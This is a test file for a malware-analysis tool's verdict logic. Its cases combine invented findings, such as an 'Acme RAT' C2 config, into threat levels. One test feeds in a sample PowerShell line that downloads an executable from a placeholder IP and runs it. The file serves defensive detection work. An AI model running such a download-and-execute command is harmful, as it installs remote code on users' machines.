"""The verdict of a case. Every finding, family and address is invented."""

from __future__ import annotations

import io

import pytest

from docutracex import cases, marks, mdreport, verdict
from docutracex.config import settings
from docutracex.storage import CasePaths, read_json, write_json


def F(rule: str, severity: str = "high", detail: str = "", state: str = "unreviewed", source: str = "x") -> dict:
    return {"id": rule, "source": source, "rule": rule, "severity": severity, "detail": detail or rule, "location": "a", "mark": {"state": state}}


C2 = {"c2": {"configs": [{"family": "Acme RAT", "kind": "configuration", "finding_id": "c2:acme", "c2": ["203.0.113.9:443"], "summary": {"C2": ["203.0.113.9:443"]}}]}}


@pytest.mark.parametrize(("found", "modules", "level"), [
    ([], {}, "none"),
    ([F("ps_download", "medium"), F("ps_deobfuscated", "medium")], {}, "none"),
    ([F("c2:acme")], C2, "malicious"),
    ([F("c2:acme", state="false_positive")], C2, "none"),
    ([F("ps_exec"), F("ps_download")], {}, "malicious"),
    ([F("ps_exec"), F("ps_exec")], {}, "suspicious"),                                             # the same thing twice is one thing
    ([F("pe_packed", detail="High entropy (T1027.002)"), F("domain_lookalike_brand")], {}, "suspicious"),       # only looks
    ([F("ps_exec", state="true_positive")], {}, "malicious"),
    ([F("ps_exec", state="informational")], {}, "none"),
    ([F("ps_download", "medium"), F("ps_exec", "medium"), F("ps_hidden", "medium")], {}, "suspicious"),
    ([F("ps_exec", "medium"), F("ps_iex", "medium"), F("vbs_shell", "medium")], {}, "none"),       # three ways of the same
    ([F("encrypted_archive", "medium", "ZIP archive is password protected")], {}, "inconclusive"),
    ([F("not_a_zip")], {}, "none"),
    ([F("reputation:file")], {}, "malicious"),
    ([F("email_verdict", "medium")], {"mailrules": {"verdict": {"verdict": "suspicious"}}}, "suspicious"),
    ([F("c2:dynamic_analysis", "medium", "Loader with an encrypted payload")], {}, "suspicious")])
def test_levels(found: list, modules: dict, level: str) -> None:
    v = verdict.build(found, modules)
    assert v["level"] == level, v
    assert v["summary"] and v["why"]


def test_a_failed_step_is_not_silence() -> None:
    v = verdict.build([], {}, [{"step": "pdf: parser", "status": "error"}, {"step": "b", "status": "ok"}])
    assert v["level"] == "inconclusive" and v["unread"] == ["This step failed: pdf: parser"]


def test_what_it_does_is_told_in_order() -> None:
    mods = {**C2, "powershell": {"scripts": [{"resolution": {"downloads": [{"url": "https://visor.example/a.exe", "use": "saves it, then runs it", "resolved": True}]}}]}}
    v = verdict.build([F("c2:acme"), F("lnk_run_key", "medium", "[a.lnk] [b] Writes a Run key · T1547.001"), F("ps_exec", detail="Runs code (T1059.001)")], mods)
    assert [s["id"] for s in v["steps"]] == ["run", "fetch", "persist", "talk"]
    by = {s["id"]: [i["text"] for i in s["items"]] for s in v["steps"]}
    assert by["fetch"] == ["https://visor.example/a.exe (saves it, then runs it)"] and by["talk"] == ["Acme RAT: 203.0.113.9:443"]
    assert by["persist"] == ["Writes a Run key"] and by["run"] == ["Runs code"]                    # no file name, no technique number
    assert v["summary"] == "Recognised as Acme RAT. It runs commands or code, downloads from the internet, stays on the computer and talks to its own server."
    assert v["proofs"][0]["rule"] == "c2:acme"


def test_a_family_without_servers_does_not_talk() -> None:
    v = verdict.build([F("c2:acme")], {"c2": {"configs": [{"family": "Acme RAT", "kind": "indicators", "finding_id": "c2:acme", "c2": []}]}})
    assert v["level"] == "malicious" and v["steps"] == [] and v["summary"] == "Recognised as Acme RAT." and "recognised" in v["why"]


@pytest.fixture
def case(tmp_path, monkeypatch):
    monkeypatch.setattr(settings, "cases_dir", tmp_path)
    m = cases.create_case(io.BytesIO(b"hola"), "factura.ps1", cases_dir=tmp_path)
    p = CasePaths(m["analysis_id"], cases_dir=tmp_path)
    write_json(p.subresult("findings"), {"findings": [{k: v for k, v in F(r).items() if k != "mark"} for r in ("ps_exec", "ps_download")]})
    return m["analysis_id"], p


def test_it_follows_the_marks_everywhere(case) -> None:
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.report import build_report_html
    aid, p = case
    c = TestClient(create_app())
    assert c.get(f"/api/cases/{aid}/components").json()["verdict"]["level"] == "malicious"
    r = c.put(f"/api/cases/{aid}/marks/ps_exec", json={"state": "false_positive"}).json()
    assert r["verdict"]["level"] == "suspicious" and read_json(p.summary)["verdict"] == "suspicious"
    assert next(x for x in cases.list_cases(p.root.parent) if x["analysis_id"] == aid)["verdict"] == "suspicious"
    marks.set_mark(p, "ps_download", "false_positive")
    assert verdict.remember(p)["level"] == "none"
    assert "Verdict: <span" in build_report_html(aid) and "No signs" in build_report_html(aid)
    assert "## Verdict: No signs" in mdreport.build_one(aid, "summary")["markdown"]


def test_the_analysis_leaves_it_in_the_summary(tmp_path) -> None:
    from docutracex import analyze
    code = b"$u='http://198.51.100.7/a.exe'; (New-Object Net.WebClient).DownloadFile($u,'C:\\Users\\Public\\a.exe'); Start-Process C:\\Users\\Public\\a.exe\n"
    m = cases.create_case(io.BytesIO(code), "factura.ps1", cases_dir=tmp_path)
    analyze.analyze_case(tmp_path / m["analysis_id"])
    assert read_json(CasePaths(m["analysis_id"], cases_dir=tmp_path).summary)["verdict"] in ("malicious", "suspicious")
